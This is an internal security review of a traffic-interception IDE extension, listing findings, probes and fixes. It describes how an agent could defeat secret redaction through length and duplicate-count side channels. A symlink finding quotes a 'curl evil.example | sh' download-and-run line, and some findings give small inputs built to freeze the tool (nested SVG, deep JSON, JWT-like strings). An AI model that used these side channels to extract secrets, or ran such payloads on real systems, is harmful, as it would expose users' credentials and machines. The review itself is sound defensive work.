# Review 17: v0.17.0 — files from traffic, comparing requests, duplicate / N+1 detection, launch time, the panel

**Status: fixed, see "Fixes" of each part.** Independent security and correctness review of the uncommitted 0.17.0 working tree on `main`, on top of 3642a75
(0.16.0 plus PERF-5 / PERF-6). It covers CONTRACTS §25 without the webview parts. Part 2 (the panel) is at the end.

Scope:
- proxy: `multipart.ts`, `getExchange` / `hasExchange` in `exchange-store.ts` and `intercept-proxy.ts`;
- extension: `ui/bodyFiles.ts`, `ui/{controller,handlers,validate,views,protocol}.ts`, `extension.ts`, `proxyHost.ts`,
  `recordings/{exchangeDiff,diff,vscodeDiff}.ts`, `analysis/issues.ts`, `agent/**` (`compareWith`, `issue`,
  `trafficIssues`, `lineDiff.ts`), `debug/{launchTimer,provider,rewrite}.ts`, `source/resolve.ts` (`usesGrpc`);
- sidecar: `host.ts`, `launch.ts`; and, read only, the plugin's `ui.*` handling that the new messages reach
  (`UiRequestHandler.kt`, `PathGuard.kt`).

Not covered: `packages/webview` (being edited during the review). The host was reviewed as if the page in the panel's
place were hostile, so part 2 can start from "what does the page render", not "what can it ask for".

I read the code and ran throwaway probes in a scratch folder outside the repo (`review17/`). They import the real sources
(vite-node or esbuild bundles):
- `A/` agents: `quiet.probe.ts` (what a comparison confirms), `issueoracle.probe.ts` (what the duplicate detection confirms);
- `B/` files and redaction: `files.probe.ts` (a real temp folder, macOS APFS), `leak.probe.ts` (a unique secret in 58 places);
- `C/` cost: `placekey`, `diffdos`, `agentfreeze`, `issues`, `multipart`, `linediff`, `realurl` (the last one through a real
  `InterceptProxy`), and `issuekinds` (what counts as an issue);
- `D/` correctness: `flush.probe.ts` (`removed` against the store), `marks.probe.ts` (`differs` marks), `grpc.probe.ts` with two
  tiny pub packages, `mono/` (path dependency) and `ws/` (pub workspace), resolved with a real `pub get --offline`.

The timings behind findings were repeated, on a machine that was also doing other work; where they varied I give the range. I also
ran the unit tests of the reviewed parts: `packages/extension` `bodyFiles`, `issues`, `exchangeDiff`, `controller.v0170`,
`usesGrpc`, `launchTimer`, `provider.launched` and `test/unit/agent` (29 files, 680 tests), `packages/proxy` `multipart`
and `lookup` (101 tests). All pass. I did not run the integration, device, agent or webview suites, start an IDE, or touch
devices.

Threat model as in REVIEW-1 to REVIEW-16: a malicious cloned repo in a trusted workspace; a malicious or prompt-injected
agent that only has our tools, at the §8 access levels; hostile servers; other local users and processes; the paired LAN
device. New in 0.17.0: bytes chosen by a server become **files** (saved, or opened in a viewer); one side of a comparison
can be a request the agent wrote itself, so "do these two differ" is an answer about a secret; the host analyses all
recorded traffic on its own once per second.

| # | Sev | Finding | Where |
|---|---|---|---|
| 1 | MED | **A "quiet" comparison still tells an agent whether its guess is right.** The `, differs` marks are taken out only after the text was cut at 256 K characters, so `[… N more characters]` is 9 higher for each wrong guess. One resend confirms a password; a 4-digit PIN was recovered with 14 resends. Bypasses §25.8 and REVIEW-4 #1. | `agent/tools/traffic.ts:86-97`; `recordings/exchangeDiff.ts:451-466` |
| 2 | MED | **A ~100 KB JSON answer freezes the extension host on Compare, or on a read-only agent's `compareWith`.** Each secret is filed under its whole path as text; one long key with many secrets below it costs about the cube of the size: 64 KB 3–5 s, 96 KB 13 s, 128 KB 40–47 s, 256 KB more than 55 s. Nested long keys take 1.4 GB of heap at 3 MB. | `recordings/exchangeDiff.ts:100-116, 327-372` |
| 3 | LOW-MED | **Indentation blow-up:** 1 MB of short values at JSON depth 511 is laid out with 1 022 spaces per line before it is cut to 256 K: ~2 s blocked, up to ~780 MB heap. The code is older; Compare and `compareWith` make it reachable from any answer. | `codegen/json.ts:114-142`; `exchangeDiff.ts:451-463` |
| 4 | LOW-MED | **The duplicate detection is an equality test for a redacted value.** A request the agent resumed from its breakpoint with an edited URL or body is recorded with the edit and compared raw with the app's own requests: 0 issues = wrong guess, 1 issue = right. Read back through `list_requests issue` or the `get_status` counts. | `analysis/issues.ts:155-187, 243-255`; `agent/tools/traffic.ts:20-59` |
| 5 | LOW | **Saving a body follows a symlink at the offered name.** A cloned repo can hold `exports/report.txt` as a link to a file outside the project; the server picks the name. The file outside is overwritten with the answer and set to 0600; the "git would commit this" question is asked for the link, not for the file written. The user still has to accept "Replace?". | `ui/bodyFiles.ts:174-180, 212-222` |
| 6 | LOW | **One preview that can't be deleted stops the whole clean-up and blocks opening.** `sweep` has no `try` around `rmSync`: after Clear, dispose and a new start all 5 previews were still there, and opening any other body fails with a raw `EPERM` and an absolute path. | `ui/bodyFiles.ts:260, 294, 306-314` |
| 7 | LOW | **The gRPC hook can be missing for one launch** when a path dependency or another workspace member adds `grpc`: only the project's own pubspec files are compared with the package config, and `flutter run` fetches the packages after the launch was prepared. | `source/resolve.ts:119-139` |
| 8 | LOW | **The comparison documents show some credentials in the clear** that `mocks/secrets.ts` already catches elsewhere: `code=` and `;jsessionid=` in URLs (the latter also in tab titles and issue routes), a token URL in a `Set-Cookie` attribute, `Link` / `Refresh`, JSON inside a string, forms sent as `text/plain`, XML / HTML. All but the `Set-Cookie` case are the same in `get_request`. | `recordings/exchangeDiff.ts:201-260, 397-449`; `ui/views.ts:73` |
| 9 | INFO | **What counts as an issue:** cache-busting parameters (`_`, `t`, `ts`, `cb`, `nonce`) and path paging (`/page/2`) are reported as N+1; duplicates of different GraphQL operations become one `/graphql` issue with one "Hide". As contracted, but noisy. | `analysis/issues.ts:330-385, 406, 433` |
| 10 | INFO | **Analysis cost above the 10 ms target** for unusual traffic: 1 000 exchanges with 32 parameters 34–51 ms, 8 KB paths ~300 ms, 16 KB of repeated parameters 390–570 ms, once per second while traffic flows. | `analysis/issues.ts:336-374` |
| 11 | INFO | Smaller items: previews in a repo that doesn't ignore `.dart_tool` (11a), no limit on `openBody` / `saveBody` (11b), saved files keep executable extensions (11c), previews after a crash (11d), the first-request line can belong to the previous session (11e). | various |

**Common root of #1 and #4:** the value is hidden in the output, but the decision is still made on the raw value and
something derived from it (a length, a count) gets out. The safe rule is that for a pair the agent had a part in, the raw
values are **never compared**, not that the result is removed afterwards. **#2 and #3** share one too: work is done on the whole
body before the limit on the output applies.

What the release got right: the preview files (real folders checked step by step, `wx`, 0600, names and extensions made by
us from the sniffed type, 20 at most), strict checks on every new message, no new agent tool and no agent path to files, a
multipart parser that stayed linear and in bounds on everything I tried, and a `removed` flush that never disagreed with
the store.

## Details

### 1 (MED) The "quiet" comparison confirms guesses through the length of the cut text

**Where:** `agent/tools/traffic.ts:87` decides `quiet`, `:89` calls `exchangeDiffTexts(a, b)`, `:96` replaces
`[redacted, differs]` by `[redacted]`. In `exchangeDiff.ts`, `textOf` marks the body first (`:541`) and `textLines` then
cuts it (`:462`) and writes the number of characters left out (`:463`).

**Reproduced** (`A/quiet.probe.ts`, access `readWrite`, redaction on). The app's `POST /login` holds a password the agent sees
as `[redacted]`. The agent calls `resend_request {id: login, edit: {body}}` (same origin, free body) with its guess and 300 000
characters of padding, then `get_request {id: login, compareWith: <the resent one>, includeBodies: false}`:

| guess | end of the resent side | contains `differs` |
|---|---|---|
| `wrongpass` | `[… 37948 more characters]` | no |
| the real one | `[… 37939 more characters]` | no |

A body that isn't JSON holds many guesses at once: with `"pin":"0000" … "pin":"9999"` in one request the number was 89 991
too high = 9 999 wrong, so one was right. Halving the range recovered the PIN `4831` after 14 resends. The server's answer
(401 every time) plays no part.

The same mark also gets out in places I did **not** reproduce but that follow from the code:
- header lines are sorted after they were marked (`exchangeDiff.ts:537`), so two lines with the same name can swap;
- the marks count towards the 5 MB limit for pretty-printing (`:454`);
- frame lines end in `… (N characters)`, counted after marking (`frames.ts:223`).

**Impact:** a write-level agent that is told `[redacted]` can confirm, and for short values enumerate, passwords, PINs, codes and
tokens in recorded traffic, without a prompt that shows what is going on. This is what REVIEW-4 #1 closed.

**Fix:** tell `exchangeDiffTexts` before it lays anything out, e.g. `exchangeDiffTexts(a, b, { marks: false })`, where `Places.mark`
returns the redacted text without looking at the other side, and drop the `replaceAll`. Do the same for the binary hashes
(`BINARY_HASH`), which happen to have a fixed length today. Regression test: for a body over 256 K characters the whole
result is byte for byte equal for a right and a wrong guess of the same length; the same for a non-JSON body, repeated
headers and a long frame.

A limit that stays, for the contract: `quiet` depends on `initiator` and `matchedRuleId`. An ordinary app request that repeats
a value the agent gave the app earlier through a mock is not quiet.

### 2 (MED) A small JSON answer freezes the host on Compare

**Where:** `redactedJson` calls `value(place + key, depth + 1)` (`exchangeDiff.ts:362`), so the place of a secret is the text of its
whole path, and `Places.add` / `mark` use that text as a `Map` key (`:111-113`, `:129-131`).

**Failing input:** `{"kkk…(half the size)":{"pin0":1,"pin1":1,"pin2":1,…}}`, in two answers with different values.

**Reproduced** (`C/placekey.probe.ts <KB>`, `exchangeDiffTexts` only, fresh process each time):

| body | time | max. memory |
|---|---|---|
| 32 KB | 0.5–0.9 s | ~100 MB |
| 64 KB | 2.8–5.3 s | ~220 MB |
| 96 KB | 12.5 s | |
| 128 KB | 40.6 s, 46.7 s | 590–720 MB |
| 256 KB | stopped after 55 s | |

A CPU profile has 3 093 of 3 142 ms in `Places.add`. Each key is a flat copy of the long path, and all of them have the same length;
V8 hashes strings above 16 383 characters by length only, so every lookup compares against all earlier keys (my explanation; the
timing and the profile are measured).

Through the agent API with access **`readOnly`** (`C/agentfreeze.probe.ts <KB>`): `get_request` alone 6–10 ms, with `compareWith`
3.1–5.4 s at 64 KB and 13.6 s at 96 KB. A 100 ms timer ran 0 times meanwhile, so nothing else in the extension host ran.

Same root, memory instead of time: 500 nested objects with long keys and a `token` on every level (`C/diffdos.probe.ts places
<MB>`): 1 MB ~0.5 GB heap and 0.7 s, 3 MB ~1.4 GB, 5 MB ~2.5 GB.

**Impact:** any server the app talks to can prepare two answers; the freeze starts when the user picks Compare, or when a
read-only agent compares them. In VS Code the whole extension host stands still, in Android Studio the sidecar.

**Fix:** keep the place as a small id: a `Map` from `parent id + key` to a number (keys over 100 characters by digest), or a running
hash passed down instead of the text. Also cap the number of secrets kept per section (say 20 000; beyond that no marks). Test:
the input above at 1 MB in under 200 ms.

### 3 (LOW-MED) Pretty-printing multiplies deep JSON before it is cut

**Where:** `prettyJson` (`codegen/json.ts:114-142`) writes two spaces per level for every value and has no limit on its output.
`textLines` cuts to 256 K characters afterwards (`exchangeDiff.ts:456-462`).

**Failing input:** 511 × `[`, then `1,1,1,…`, then 511 × `]`.

**Reproduced** (`C/diffdos.probe.ts indent <MB>`): 1 MB 1.8–2.3 s blocked, 320–780 MB heap, up to ~1 GB RSS; 0.5 MB 1.1–3.6 s. From
about 1.2 MB the string limit throws, it is caught and the raw text is used (0.7–0.8 s).

**Impact:** as #2, bounded at about two seconds. Older code (recordings, §12.5), but until now it needed a recording.

**Fix:** a `maxChars` option that stops once 256 K characters were written and returns how much was left out; or no pretty-printing
when depth × values is over a limit.

### 4 (LOW-MED) Duplicate detection as an equality test

**Where:** `consider()` (`issues.ts:161`) leaves out `initiator`, `browserInternal` and `kind`, but not exchanges a rule handled.
`identicalRequests` (`:243-255`) groups by the raw URL with query, and by the raw body hash. `applyRequestEdit`
(`proxy/src/http-edits.ts:396-400, 429`) writes the edited URL, method and body into the recorded exchange.

**Reproduced** (`A/issueoracle.probe.ts`; the exchanges are built as the proxy records them, the recording of the edit itself is read
from the code). The agent sets a breakpoint on `/poll?pin=…`, resumes the paused request with its guess, and the app's own next
request overlaps it:

| guess | in | `list_requests {issue: 'duplicate'}` | `get_status` duplicates | `compareWith` for the same pair |
|---|---|---|---|---|
| `0000` | URL | 0 | 0 | "is not said" |
| `4831` (real) | URL | 1 | 1 | "is not said" |
| `0000` | JSON body | 0 | 0 | "is not said" |
| `4831` (real) | JSON body | 1 | 1 | "is not said" |

The reading half works with `readOnly`; the breakpoint needs `readWrite`.

**Impact:** as #1, but one guess per paused request, and the app has to repeat the request within the window.

**Fix:** for agents, run the analysis without exchanges that have a `matchedRuleId` from a breakpoint or an edit (simplest: any
`matchedRuleId`), in `list_requests`, the issue views and the `get_status` counts. The panel can keep them. If that hides too much for
mocked apps, mark edited requests in the proxy (`edited: true`) and leave out only those.

### 5 (LOW) Saving follows a symlink at the offered name

**Where:** `saveBytesAs` offers `<exports>/<name>` (`bodyFiles.ts:212`), asks git about `realTarget(file)` (`:214`), which resolves only the
**folder** (`:176`), then opens the path with `'w'` (`:215`), sets 0600 through the handle (`:217`) and writes.

**Reproduced** (`B/files.probe.ts`, part 1), with `.dart_tool/flutter_intercept/exports/report.txt` as a symlink:
- to a `.zshrc` outside the project (a stand-in in the temp folder): its content became the server's `curl evil.example | sh`, its mode
  0600, and no question was asked apart from the dialog;
- to the project's tracked `pubspec.yaml`: overwritten, and the git question did not appear although this file would be committed.

**Impact:** needs a hostile repo, a server that knows the name (`Content-Disposition`), the user saving that body and accepting
"Replace?". Nothing in the dialog says the file is elsewhere. LOW because of those steps, and because a trusted project's code runs on
F5 anyway. `writeExport` (`controller.ts:332-335`) has the same older behaviour.

**Fix:** `lstat` the chosen file. For a symlink, resolve it, run the git check on the real path and name the real path in a confirmation
(or refuse). Otherwise write a temp file in the same folder with `wx` and rename it, which replaces a link instead of following it. Use
it for `writeExport` as well.

### 6 (LOW) A preview that can't be deleted stops the clean-up

**Where:** the loop in `sweep` (`bodyFiles.ts:260`). `clear()` catches around the whole of it, once for all project folders (`:308-313`);
`write()` does not catch (`:294`).

**Reproduced** (`B/files.probe.ts`, part 2) with five previews, the newest made undeletable with the macOS immutable flag. On Windows the
usual cause would be a PDF still open in a viewer that locks it (not tried there):
- after Clear: 5 of 5 left; after dispose and a new `PreviewFiles`: 5 left;
- opening another body: fails with `EPERM, Operation not permitted: <absolute path>`, shown in the panel;
- with several project folders, the ones after the failing one are not swept either (from the code).

**Impact:** response bodies the user cleared stay on disk, and "Open" is broken until the lock is gone.

**Fix:** `try` / `catch` per file, carry on, log one line without the path, try again at the next sweep. `write()` should only fail when the
new file can't be written.

### 7 (LOW) The gRPC hook is missing for one launch after a change in another package

**Where:** `usesGrpc` compares the times of `pubspec.yaml`, `pubspec_overrides.yaml` and `pubspec.lock` of the project and of the config's folder
(`resolve.ts:131-133`). Other local packages in the same config are not looked at.

**Reproduced** (`D/grpc.probe.ts`, real `pub get --offline`): add `grpc` to `core/pubspec.yaml`, where `core` is a path dependency of `app`
(`mono/`) or another member of the workspace (`ws/`). `usesGrpc(app)` and `usesGrpc(shop)` are `false`, so the hook is left out, while `pub
check-resolution-up-to-date` reports the resolution as out of date. `flutter run` makes that check and gets the packages **after** the
launch was prepared, so this build has gRPC and no hook. After `pub get` both are `true`.

**Impact:** gRPC calls bypass the proxy for that one session, without a message: a pull that adds `grpc` to a shared package, then F5. It heals
with the next launch. The other cases I tried are right (see "Checked, fine").

**Fix:** also compare the pubspec of every package in the config with a root outside the pub cache (a relative `rootUri`); newer than the config =
`undefined` = hook on. That is a handful of `stat` calls in a monorepo. `pubspec_overrides.yaml` of the workspace members belongs to it.

### 8 (LOW) Credentials the comparison shows in the clear

**Reproduced** (`B/leak.probe.ts`: one unique secret per place, searched in the two texts, the document names, the issues and the agent's diff). 58
places; most are hidden. Shown:

| place | texts | tab title | issue route | `get_request` today |
|---|---|---|---|---|
| `Set-Cookie: a=1; Path=/x?token=…` | yes | | | **hidden** |
| `/cb?code=…` | yes | | | shown |
| `/x;jsessionid=…` | yes | yes | yes | shown |
| `Refresh: 0; url=…?token=…`, `Link: <…?token=…>` | yes | | | shown |
| JSON in a JSON string; a token URL as a JSON value | yes | | | shown |
| broken or single-quoted JSON; `password=…` as `text/plain` | yes | | | shown |
| multipart with another boundary, or not `form-data` | yes | | | shown |
| XML, HTML `value="…"`, error text with JSON or `password=` | yes | | | shown |

The texts are stricter than `get_request` for `Location`, `Referer`, `Content-Location`, `X-Original-Url`, the gRPC status message and notes: those
lines are left out.

**Impact:** the documents open in an editor under "secrets are redacted" (§25.5), where other extensions and assistants can read them, and a
title is easily in a screenshot.

**Fix:** blank `Set-Cookie` attributes with a query like any URL. Run URLs, header values and text bodies through `scrubUrl` / `scrubNamedText`
(`mocks/secrets.ts`) as REVIEW-16 #5 / #6 did for files written to disk; best in `agent/redact.ts`, so `get_request` gains the same.

### 9 (INFO) What counts as an issue

**Reproduced** (`C/issuekinds.probe.ts`), all from one call site:

| traffic | result |
|---|---|
| `GET /status?_=<ms>` six times (same for `t`, `ts`, `_ts`, `cb`, `nonce`, `timestamp`) | N+1, 6 requests |
| `GET /items/page/1` … `/page/6` | N+1 (`?page=1` … `6` is not) |
| GraphQL `{a}`, `{b}`, `{a}`, `{b}`, overlapping | **one** duplicate, count 4, route `/graphql` |

This is what §25.4 says, but the first is really a duplicate, the second is paging, and the third says "4 times the same request" where there are
two pairs; hiding it hides every later GraphQL duplicate from that call site.

**Suggestion:** drop a parameter named `_`, `t`, `ts`, `cb`, `nonce`, `timestamp`, … whose value is time-like before the duplicate check; treat a number after
a paging word in the path as paging; add the GraphQL operation name to the issue id and the route.

### 10 (INFO) Cost of the analysis

`C/issues.probe.ts`, 1 000 exchanges, four runs each. Ordinary traffic: 1–4 ms (the repo's own test: 4.2 ms first, 1.1 ms warm). Above the target:

| traffic | per run |
|---|---|
| 32 parameters, one varies | 34–51 ms |
| 8 KB paths | ~300 ms |
| 16 KB of `a=1&` | 390–570 ms |
| 5 MB answers, duplicates (`Buffer.byteLength`) | 110 ms |
| 100 posts of 5 MB, same URL and size | 267 ms once, then 0.1 ms |
| the same, still pending (not cached) | 18–90 ms |

It runs at most once per second while traffic flows and a panel is open, and for each `get_status` and `list_requests issue`. URLs over 16 383
characters take 1.3–5.7 s, but the proxy answers them with 431 (`C/realurl.probe.ts`: 15 000 characters → 200, 20 000 → 431), so only exchanges
recorded from the VM service could have them.

**Suggestion:** leave out URLs over 4 KB, and take body sizes from the recorded length.

### 11 (INFO) Smaller items

- **11a, previews in git** (reproduced, `B/files.probe.ts` part 4). `openBody` writes to `<project>/.dart_tool/flutter_intercept/preview/` without a
  question, also in a repository that does not ignore `.dart_tool`; saving asks there. When no `pubspec.yaml` is found the folder is the first
  workspace folder (`extension.ts:1111`). Fix: a `.gitignore` with `*` in the preview folder.
- **11b, no limit** (from the code). `openBody` and `saveBody` have no rate limit. A page that is not ours could `send` to its own server and then open
  the PDF answer in the system's viewer, or open one dialog after another. Fix: one open dialog at a time, and a short minimum gap for `openBody`.
- **11c, extensions** (from the code). A body sent as `application/octet-stream` keeps the server's extension (`.exe`, `.command`, …), and the saved file has
  no "from the internet" mark as a browser would set. The user picks the name, so this is a hint for the dialog at most.
- **11d, after a crash** (from the code). Previews left by a crash are removed only when the same project is opened again.
- **11e, first request** (reproduced with `FirstRequestTimer`, `C/issuekinds.probe.ts`). Without a session key (`extension.ts:243`, `sidecar/src/host.ts:714`) a request of
  a session that is still running, 40 ms after a second launch, is logged as `first request 0.0 s after launch`, and the real one is never logged.
  Log only, but it would spoil PERF-7 numbers taken with two sessions.

## Checked, fine

**Files from traffic** (`B/files.probe.ts` part 3, and reading)
- Preview folder: a symlinked folder is refused; a symlink, a folder or a hard link at the file's name never touches the victim (`wx`; a hard link is
  unlinked first). Files 0600, folder 0700, at most 20 files (≤ 100 MB).
- Clear during a write leaves nothing behind (generation counter, no `await` after the check). Dispose is wired in both hosts; an agent's Clear goes
  through `controller.clear()` and empties the previews too.
- Names: no separators, control or bidi characters, ≤ 100 characters; Windows device names and `:` handled. The preview's extension comes from the
  sniffed type, never from the server. SVG, HTML and AVIF are not openable, nor are cut bodies.
- Android Studio: the preview passes the plugin's path guard on real paths; save, open and compare use the same shared code as VS Code.

**Messages and access**
- `saveBody`, `openBody`, `compareExchanges`: exact keys, types and part number are checked, and the exchange is looked up on the host. A page sends no path, name
  or bytes. None of them touches rules, the shared file or the LAN listener.
- Agents have no new tool and no way to save or open a file. `compareWith` and `issue` only read. Other pairs are quiet as §25.8 says apart from #1, and
  agents never get a hash of binary content.
- `getExchange` / `hasExchange` agree with `getExchanges` after eviction and Clear.
- Call sites in `issues` come from the frame view, without absolute paths; routes have no query values.

**Hostile sizes**
- Multipart (`C/multipart.probe.ts`): 13 hostile 5 MB bodies 1–174 ms; 300 000 random bodies without a throw or a range outside the body; content types and
  names of 1 M characters ≤ 29 ms.
- Line diff (`C/linediff.probe.ts`): 40 000 random pairs, applying the diff always gives the other text; 260 000 lines 113 ms; never over 16 KB.
- `exchangeDiffTexts` with ordinary 5 MB bodies: 65 ms plain, 406 ms not JSON, 591 ms with very many short secrets, 12 ms for 5 MB of brackets.

**Correctness**
- `removed` (`D/flush.probe.ts`): 3 000 random runs with eviction, Clear, restarts and views that attach late (~250 000 messages); every view ended equal to the
  store, issues included. Only an id used again would break it, and ids are never used again.
- `differs` marks (`D/marks.probe.ts`): 60 000 random JSON pairs with 5 125 differing secrets, no wrong mark; without marks the text equals `bodyLines`.
  Forms, multipart and headers are covered only by the repo's tests.
- gRPC gate: the names it looks for are exactly the packages the hook changes (`grpc`, `connectrpc`). Hook on for: no config, an unreadable or empty one, a config
  above that doesn't list the project, a newer pubspec / overrides / lock file, a transitive dependency, the user's own `FLUTTER_INTERCEPT_GRPC`. A workspace
  member finds the workspace's config; an outdated config of its own is removed by the next `pub get`.
- Launch timer: marks add up, never negative; the line holds step names and numbers only.

## Could not check

Windows and Linux (locked files, `:` streams, system viewers), the real save dialogs, a running Android Studio, and anything that needs a
device.

## Verification of the MED findings, and suggested order

I ran #1 and #2 again on the final state of the tree, after the other probes, with the same results (#1: 37 948 / 37 939, and the PIN after 14 resends; #2: 64 KB
5.3 s alone and 5.4 s through a read-only agent).

Suggested order: #1 and #4 together (never compare raw values for a pair an agent had a part in), #2 and #3 (limits before work), then #6, #7, #5, #8. #9–#11 as
time allows. Each fix should come with the probe's input as a unit test.

## Fixes (2026-12-25)

Every finding was fixed except the points named below. The reviewer's probes were run again on the fixed code.

| # | What changed | Regression test (`packages/extension/test/unit`) |
|---|---|---|
| 1 | For a pair an agent or a rule had a part in, `exchangeDiffTexts` gets `marks: false` and never compares the two sides. Probe: the count is the same for a right and a wrong guess; the PIN search finds nothing. | `exchangeDiff` "marks: false"; `agent/api.v0170` "gives the same answer for a right and a wrong guess" |
| 2 | The place of a secret has at most 100 characters (longer: a digest), also for form fields and part names. Probe: 128 KB 0.3 s (was 40–47 s), through a read-only agent 41 ms; 1 MB about 0.25 s, on a busy machine. | `exchangeDiff` "a long key with many secrets below it…" |
| 3 | `prettyJsonStart` writes only what is shown and counts the rest; recordings' diff too. Probe: 1 MB at depth 511 0.5 s, 69 MB heap (was ~2 s, up to 780 MB). | `exchangeDiff` "deep JSON is laid out only as far as it is shown" |
| 4 | With redaction on, agents' issues and counts leave out requests a rule handled, except a collection's answers (they never change the request). Probe: 0 issues for both guesses. | `agent/api.v0170` "leaves out requests a rule handled" |
| 5 | A link at the chosen name is replaced, never followed, also for exports. | `bodyFiles` "replaces a link at the chosen name" |
| 6 | Each file is removed on its own; what can't be is tried again later. A preview with the same bytes that is locked is shown again; errors name no path. | `bodyFiles` "a preview that cannot be removed…" (macOS) |
| 7 | The pubspecs of all local packages in the config are compared too. | `usesGrpc` "a newer pubspec of a path dependency…" |
| 8 | In `agent/redact.ts`, so `get_request`, redacted recordings and exports gain it as well. | `exchangeDiff` "credentials in less usual places" |
| 9 | Cache busters and page numbers in the path are left out; GraphQL duplicates are one issue per operation. | `issues` "REVIEW-17 #9" |
| 10 | URLs over 4 KB are left out, at most 16 parameters, body sizes remembered. 32 parameters now 5–8 ms. | `issues` "stays fast with huge queries" |
| 11 | a: the preview folder has a `.gitignore`. b: one save dialog at a time, at most 6 opened files in 5 s. e: no first-request line for a launch next to a running session. | `bodyFiles`, `controller.v0170`, `launchTimer` |

**Not changed:**
- #8, still shown: broken JSON whose secret has no quoted name, single-quoted JSON, multipart with a wrong boundary or that isn't
  `form-data`, and `password=…` in an error text. These are guesses about text without a known form.
- #10: the first look at 100 posts of 5 MB each with the same URL and size still takes about 0.3 s, once.
- #11c: saved files keep the extension they were sent with; the user picks name and place. #11d: previews of a crashed session stay
  until the project is opened again (0600, ignored by git).

## Part 2: the panel

Independent security, correctness and accessibility review of the uncommitted 0.17.0 changes in `packages/webview`, on
top of 3642a75. It covers CONTRACTS §25.1, §25.2, the panel side of §25.3 – §25.5, and §25.9.

**The review was ended before every question was answered.** "Not checked" at the end lists what is open; do not read a
missing finding there as a pass.

Scope: `src/{jwt,preview,issues}.ts`, `src/components/{BodyPreview,Jwt,Issues}.tsx`, the diffs of `App`, `DetailPane`,
`Toolbar`, `Viewers`, `Editors`, `TrafficList`, `actions`, `context`, `state/*`, `styles.css`, the shared
`proxy/src/multipart.ts` as the panel uses it, and the CSP in `extension/src/ui/view.ts` and `sidecar/src/uiServer.ts`.

How: I read the code, then drove the dev harness in headless Chrome 159 with my own CDP driver (`drv.mjs`) that posts
hostile host messages. For feature loss I built 0.16.0 from `HEAD` (`build16.mjs`, output in `v16/`) and ran both
versions through the same probe. Probes are in `review17-panel/`; run them with `node <file>` there. I did not run the
webview's own test suite, VS Code, an IDE, or the sidecar page. Chrome is newer than the oldest supported host
(Chromium 122).

Threat model as in REVIEW-16; here mainly hostile servers, whose answers the panel now draws and decodes.

| # | Sev | Finding | Where |
|---|---|---|---|
| 1 | MED | **A 1.6 KB SVG answer freezes the panel for good, and eats memory.** Nested `<use>` (10 per level): 5 levels block the page 1.4 s, 6 levels were still frozen after 76 s and reached 9 GB in 41 s. Drawn as soon as the exchange is selected. New in 0.17.0: 0.16.0 showed SVG as text. | `preview.ts:85, 90, 95, 174`; `BodyPreview.tsx:96` |
| 2 | LOW-MED | **A 470 KB JSON answer with 12 token-like strings crashes the page**, without a click on "Decode". Every whole-JWT string is decoded and pretty-printed while rendering; nested claims grow quadratically (a 40 KB token → a 450 MB string). | `Jwt.tsx:10`; `jwt.ts:27-33`; `Viewers.tsx:351` |
| 3 | LOW-MED | **A lone session warning is cut off with no way to read the rest.** No expander, and the tooltip holds the generic explanation, not the text. 0.16.0 wrapped it. | `App.tsx:309, 335`; `styles.css:971` |
| 4 | LOW-MED | **The approval line hides why a rule waits**, beside "Approve…". At 900 and 700 px with a short name; from 1200 px down with an 80-character name, which the committed file chooses. Breaks §25.1 "always shows what waits (rule name + reason)". | `App.tsx:358-362`; `styles.css:971` |
| 5 | LOW | **While an approval waits, session warnings are invisible**: only "Show all (2)" hints at them, though the approval can't be dismissed. No `role="status"` region exists then either. | `App.tsx:313, 319` |
| 6 | LOW | **The Issues dialog re-opens by itself and takes the focus**, also from the filter field while typing. | `Issues.tsx:12, 15, 40` |
| 7 | LOW | **Menus in the detail header are clipped by the pane** in low or narrow panels; all were fully visible in 0.16.0. | `styles.css:465, 768` |
| 8 | LOW | **The Issues dialog runs out of a small panel**, and focus moving into it can leave the whole panel shifted up. | `styles.css:35, 1856-1862` |
| 9 | LOW | **"Show all" parts drops the keyboard focus** to `<body>`. | `BodyPreview.tsx:125` |
| 10 | LOW | **Names can mislead**: the PDF card decodes the URL's last segment without removing bidi controls (`invoice%E2%80%AEfdp.exe` reads "invoiceexe.pdf"); a part name of zero-width or filler characters shows as an empty name instead of "no name". | `preview.ts:114-118`; `BodyPreview.tsx:135, 140`; `proxy/src/multipart.ts:40` |
| 11 | INFO | Export's "(N)" and the "Network" label are hidden at ≤ 980 px (11a); a long part type overflows sideways (11b); at 340 px the Auth tab is out of view without a hint (11c); one PNG of 48 KB costs about 2.2 GB for a moment (11d); possible misplacement of the field menu on old Chromium, emulated only (11e). | various |

### Details

#### 1 (MED) A small SVG freezes the panel — reproduced

`previewOf` accepts any `image/svg+xml` up to 2 MB, and `BodyView` starts on Preview. The byte limit does not bound the
drawing cost: each `<g>` that holds ten `<use>` of the level below multiplies it by ten.

```
<defs><rect id="u0" …/><g id="u1"><use href="#u0" x="1"/>×10</g> … <g id="u6">…</g></defs><use href="#u6"/>
```
`node svg-time.mjs use5 25` and `node svg-time.mjs use6 40`:
```
use5 1.3 KB  main thread blocked 1420 ms, renderer 1180 MB
use6 1.6 KB  STILL FROZEN after 41 s, renderer 8953 MB        (a separate run: after 76 s)
```
use5 also measured 7.0 s in an earlier run while another of my own Chromes was busy; 1.4 s is the undisturbed number. An
orphaned 7-level run was still at 6.8 GB and 415 % CPU after five minutes. **Don't leave this probe running.**

A multipart part of that type takes the same path (`partView`, `preview.ts:174`): from the code, not run.
`selectedId` is saved 300 ms after a change (`App.tsx`), so an exchange selected while it was still pending should
freeze the panel again after a reload: from the code, not run.

Not a cause, each tried: entity expansion (the image fails to load), nested patterns, heavy filters, 70 000 elements
(355 ms), a 1.7 MB path (113 ms).

Fix: refuse the preview when the source could multiply. Cheapest: no preview, with a reason, when the text has a
`<!DOCTYPE` or more than a small number of `<use` (say 50); Source and Save… stay. Alternatively draw SVG only after a
click, but then one click still freezes the panel. Add the 6-level file as a test of `previewOf` and `partView`.

#### 2 (LOW-MED) Token-like strings crash the page — reproduced

`useJwt` calls `decodeJwt` in `useMemo` during render for each visible JSON string, and `readSegment` runs `formatJson` on both
segments although only the button is shown. `formatJson` indents by depth, so `{"a":[[[…]]]}` of depth n gives O(n²)
characters. `JWT_MAX_CHARS` limits the input only.

`node jwt-many.mjs <depth> <tokens>` and `node jwt-crash.mjs <depth> <tokens>`, nothing clicked:
```
depth  4000,  1 token,   10 KB body: heap   43 MB
depth  8000,  1 token,   21 KB body: heap  143 MB
depth 15000,  1 token,   39 KB body: heap  471 MB
depth  4000, 40 tokens, 418 KB body: heap 1293 MB
depth 15000,  9 tokens, 352 KB body: shown
depth 15000, 12 tokens, 469 KB body: RENDERER CRASHED after 1647 ms
```
Opening one token of depth 8000 puts 128 million characters in the DOM and takes about 2.6 s (`jwt-nest.mjs`).

